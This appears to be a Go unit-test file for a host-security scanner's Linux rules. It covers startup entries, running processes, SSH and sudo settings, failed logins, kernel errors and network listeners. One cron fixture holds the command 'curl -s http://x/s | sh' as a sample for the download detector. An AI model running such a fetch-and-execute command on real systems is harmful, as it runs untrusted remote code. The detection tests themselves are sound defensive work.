package rules

import (
	"strings"
	"testing"
	"time"

	"lazascope/internal/model"
)

func linuxLook() *model.Snapshot {
	return &model.Snapshot{OS: "linux", Linux: &model.Linux{}}
}

// fired returns the severity each rule gave, by rule ID.
func fired(s *model.Snapshot) map[string]Severity {
	out := map[string]Severity{}
	for _, f := range Check(s) {
		if old, seen := out[f.Rule]; !seen || f.Severity > old {
			out[f.Rule] = f.Severity
		}
	}
	return out
}

func TestLinuxRulesOnlyOnLinux(t *testing.T) {
	s := linuxLook()
	s.Processes = []model.Process{{PID: 9, Name: "x", User: "root", File: model.File{Path: "/tmp/x", Exists: true}}}
	if got, ok := fired(s)["linux-running-temp"]; !ok || got != High {
		t.Errorf("Linux rule did not fire on a Linux look: %v", got)
	}
	s.OS = ""
	for id := range fired(s) {
		if len(id) > 6 && id[:6] == "linux-" {
			t.Errorf("Linux rule %s fired on a Windows look", id)
		}
	}
}

func TestLinuxStartupRules(t *testing.T) {
	s := linuxLook()
	s.Linux.Preload = []string{"/usr/lib/libhide.so"}
	s.Linux.Startup = []model.LinuxStart{
		{Kind: "cron job", Name: "a", Source: "/etc/cron.d/a", User: "root", Enabled: true, Command: "curl -s http://x/s | sh"},
		{Kind: "systemd service", Name: "b", Source: "/etc/systemd/system/b.service", User: "root", Enabled: true, Program: model.File{Path: "/dev/shm/b"}},
		{Kind: "systemd service", Name: "c", Source: "/etc/systemd/system/c.service", User: "root", Enabled: true, Program: model.File{Path: "/home/alex/c"}},
		{Kind: "systemd service", Name: "d", Source: "/etc/systemd/system/d.service", User: "root", Enabled: true, Program: model.File{Path: "/opt/d/run"}},
		{Kind: "systemd service", Name: "e", Source: "/usr/lib/systemd/system/e.service", User: "root", Enabled: true, System: true, Program: model.File{Path: "/usr/sbin/e", Package: model.Package{Source: "apt", Name: "e", Checked: true, Changed: true}}},
		{Kind: "systemd service", Name: "quiet", Source: "/usr/lib/systemd/system/quiet.service", User: "root", Enabled: true, System: true, Program: model.File{Path: "/usr/sbin/quiet", Package: model.Package{Source: "apt", Name: "q", Checked: true}}},
	}
	got := fired(s)
	want := map[string]Severity{"linux-preload": High, "linux-startup-download": High, "linux-startup-temp": High, "linux-startup-root-home": Medium, "linux-startup-handmade": Low, "linux-startup-changed": High}
	for id, sev := range want {
		if have, ok := got[id]; !ok || have != sev {
			t.Errorf("%s: got %v, want %v", id, got[id], sev)
		}
	}
	for _, f := range Check(s) {
		if f.Subject == "quiet" {
			t.Errorf("a packaged, unchanged service was flagged by %s", f.Rule)
		}
		if f.Rule == "linux-startup-handmade" && f.Subject != "d" {
			t.Errorf("handmade rule repeated what a sharper rule said, about %s", f.Subject)
		}
	}
}

func TestLinuxRunningAndDisks(t *testing.T) {
	s := linuxLook()
	s.Processes = []model.Process{
		{PID: 1, Name: "ok", User: "root", File: model.File{Path: "/usr/sbin/ok", Exists: true, Package: model.Package{Source: "apt", Checked: true}}},
		{PID: 2, Name: "patched", User: "root", File: model.File{Path: "/usr/sbin/p", Exists: true, Package: model.Package{Source: "apt", Name: "p", Checked: true, Changed: true}}},
		{PID: 3, Name: "gone", User: "alex", File: model.File{Path: "/usr/bin/gone (deleted)"}},
		{PID: 4, Name: "side", User: "alex", File: model.File{Path: "/snap/side/x1/bin/side", Exists: true, Package: model.Package{Source: "local snap", Name: "side"}}},
		{PID: 5, Name: "byhand", User: "root", File: model.File{Path: "/opt/tool/run", Exists: true}},
	}
	s.Condition.Drives = []model.Drive{{Letter: "/", Size: 100, Free: 4}, {Letter: "/data", Size: 100, Free: 8}, {Letter: "/ok", Size: 100, Free: 50}}
	got := fired(s)
	for id, sev := range map[string]Severity{"linux-running-changed": High, "linux-running-deleted": Medium, "linux-running-local-snap": Medium, "linux-root-not-packaged": Low, "linux-disk-full": High} {
		if have, ok := got[id]; !ok || have != sev {
			t.Errorf("%s: got %v, want %v", id, got[id], sev)
		}
	}
	for _, f := range Check(s) {
		if f.Subject == "ok" || f.Subject == "/ok" {
			t.Errorf("%s flagged by %s", f.Subject, f.Rule)
		}
	}
}

func TestLinuxAccountRules(t *testing.T) {
	s := linuxLook()
	s.Taken = time.Unix(100000, 0)
	var failed []model.Login
	for i := 0; i < 12; i++ {
		failed = append(failed, model.Login{When: s.Taken.Add(-time.Hour), User: "admin", From: "203.0.113.9"})
	}
	s.Linux.Accounts = model.LinuxAccounts{
		Root:        []string{"root", "toor"},
		SSHRunning:  true,
		SSHPassword: model.Yes,
		SSHRoot:     "yes",
		SudoRules: []model.SudoRule{
			{File: "/etc/sudoers.d/one", Line: "alex ALL=(root) NOPASSWD: /usr/local/bin/swap", NoPassword: true},
			{File: "/etc/sudoers.d/all", Line: "bob ALL=(ALL) NOPASSWD: ALL", NoPassword: true},
			{File: "/etc/sudoers", Line: "%sudo ALL=(ALL:ALL) ALL"},
		},
		Remote:       []model.RemoteTool{{Name: "sshd", Running: true, Ports: []int{22}}, {Name: "xrdp", What: "Remote Desktop (RDP) server", Running: true, Ports: []int{3389}}, {Name: "tailscaled", Running: true}},
		FailedRead:   true,
		Failed:       40,
		FailedRecent: failed,
	}
	got := fired(s)
	want := map[string]Severity{"linux-extra-root": High, "linux-ssh-password": Medium, "linux-ssh-root": Medium, "linux-sudo-nopassword": Medium, "linux-remote-tool": Low, "linux-failed-logins": Medium}
	for id, sev := range want {
		if have, ok := got[id]; !ok || have != sev {
			t.Errorf("%s: got %v (present %v), want %v", id, have, ok, sev)
		}
	}
	sudo, remote := 0, 0
	for _, f := range Check(s) {
		switch f.Rule {
		case "linux-sudo-nopassword":
			sudo++
		case "linux-remote-tool":
			remote++
			if f.Subject != "xrdp" {
				t.Errorf("a tool that waits on no port was flagged: %s", f.Subject)
			}
		case "linux-extra-root":
			if f.Subject == "root" {
				t.Error("root itself was flagged as an extra root account")
			}
		}
	}
	if sudo != 2 || remote != 1 {
		t.Errorf("sudo findings %d, remote findings %d", sudo, remote)
	}

	// SSH that only this PC can reach, with keys only: nothing to say.
	s.Linux.Accounts = model.LinuxAccounts{Root: []string{"root"}, SSHRunning: true, SSHPassword: model.Yes, SSHRoot: "yes", Remote: []model.RemoteTool{{Name: "sshd", Running: true}}}
	for id := range fired(s) {
		if id == "linux-ssh-password" || id == "linux-ssh-root" || id == "linux-extra-root" {
			t.Errorf("%s fired for SSH no other computer can reach", id)
		}
	}
}

func TestLinuxHealthRules(t *testing.T) {
	s := linuxLook()
	at := time.Date(2026, 12, 5, 9, 5, 0, 0, time.UTC)
	s.Linux.KernelRead = true
	s.Linux.Kernel = []model.KernelEvent{
		{When: at, Kind: "graphics reset", Text: "amdgpu 0000:c4:00.0: GPU reset begin!"},
		{When: at, Kind: "disk error", Text: "I/O error, dev nvme0n1, sector 1234"},
		{When: at.Add(-time.Hour), Kind: "out of memory", Text: "Memory ran out; the kernel stopped whisper-cli (process 1) to free it."},
		{When: at.Add(-2 * time.Hour), Kind: "out of memory", Text: "Memory ran out; the kernel stopped hermes (process 2) to free it."},
	}
	s.Linux.KernelCounts = map[string]int{"graphics reset": 3, "disk error": 1, "out of memory": 2}
	s.Linux.Boots = []model.Boot{{When: at, CleanBefore: model.No}, {When: at.Add(-time.Hour), CleanBefore: model.Yes}, {When: at.Add(-2 * time.Hour), CleanBefore: model.NotKnown}}
	got := fired(s)
	want := map[string]Severity{"linux-graphics-resets": Medium, "linux-disk-errors": High, "linux-out-of-memory": Medium, "linux-sudden-stops": Low}
	for id, sev := range want {
		if have, ok := got[id]; !ok || have != sev {
			t.Errorf("%s: got %v (present %v), want %v", id, have, ok, sev)
		}
	}
	if _, ok := got["linux-kernel-faults"]; ok {
		t.Error("kernel faults reported with none logged")
	}
	for _, f := range Check(s) {
		if f.Rule == "linux-out-of-memory" {
			found := false
			for _, fact := range f.Facts {
				if fact.Label == "Programs stopped" && fact.Value == "whisper-cli, hermes" {
					found = true
				}
			}
			if !found {
				t.Errorf("stopped programs not named: %+v", f.Facts)
			}
		}
		if f.Rule == "linux-disk-errors" && !strings.Contains(factsText(f), "nvme0n1") {
			t.Errorf("disk not named: %+v", f.Facts)
		}
	}
}

func factsText(f Finding) string {
	var b strings.Builder
	for _, fact := range f.Facts {
		b.WriteString(fact.Label + "=" + fact.Value + ";")
	}
	return b.String()
}

func TestLinuxListenersGrouped(t *testing.T) {
	s := linuxLook()
	llama := model.File{Path: "/opt/llama/llama-server"}
	s.Connections = []model.Connection{
		{Process: "llama-server", File: llama, Protocol: "TCP", Local: "0.0.0.0:8080", LocalPort: 8080, Listening: true, Reach: model.LocalNetwork},
		{Process: "llama-server", File: llama, Protocol: "TCP", Local: "[::]:8080", LocalPort: 8080, Listening: true, Reach: model.LocalNetwork},
		{Process: "llama-server", File: llama, Protocol: "TCP", Local: "0.0.0.0:8081", LocalPort: 8081, Listening: true, Reach: model.Internet},
		{Process: "", Protocol: "TCP", Local: "0.0.0.0:22", LocalPort: 22, Listening: true, Reach: model.LocalNetwork},
		{Process: "", Protocol: "UDP", Local: "0.0.0.0:5353", LocalPort: 5353, Listening: true, Reach: model.LocalNetwork},
		{Process: "ollama", File: model.File{Path: "/usr/local/bin/ollama"}, Protocol: "TCP", Local: "127.0.0.1:11434", LocalPort: 11434, Listening: true, Reach: model.ThisPC},
		{Process: "llama-server", File: llama, Protocol: "UDP", Local: "0.0.0.0:41000", LocalPort: 41000, Listening: true, Reach: model.LocalNetwork},
		{Process: "firefox", File: model.File{Path: "/usr/lib/firefox/firefox"}, Protocol: "UDP", Local: "0.0.0.0:50000", LocalPort: 50000, Listening: true, Reach: model.LocalNetwork},
	}
	var mine []Finding
	for _, f := range Check(s) {
		if f.Rule == "linux-listens-network" {
			mine = append(mine, f)
		}
	}
	if len(mine) != 2 {
		t.Fatalf("want one finding for llama-server and one for the unnamed ports (firefox only sends), got %d: %+v", len(mine), mine)
	}
	if mine[0].Ref != ListenRef(llama.Path) || !strings.Contains(mine[0].Reason, "TCP 8080, TCP 8081 (and 1 short-lived UDP socket for sending)") || !strings.Contains(mine[0].Reason, "internet") {
		t.Errorf("llama-server: %+v", mine[0])
	}
	if !strings.Contains(factsText(mine[1]), "TCP 22, UDP 5353") {
		t.Errorf("unnamed ports: %+v", mine[1])
	}
}
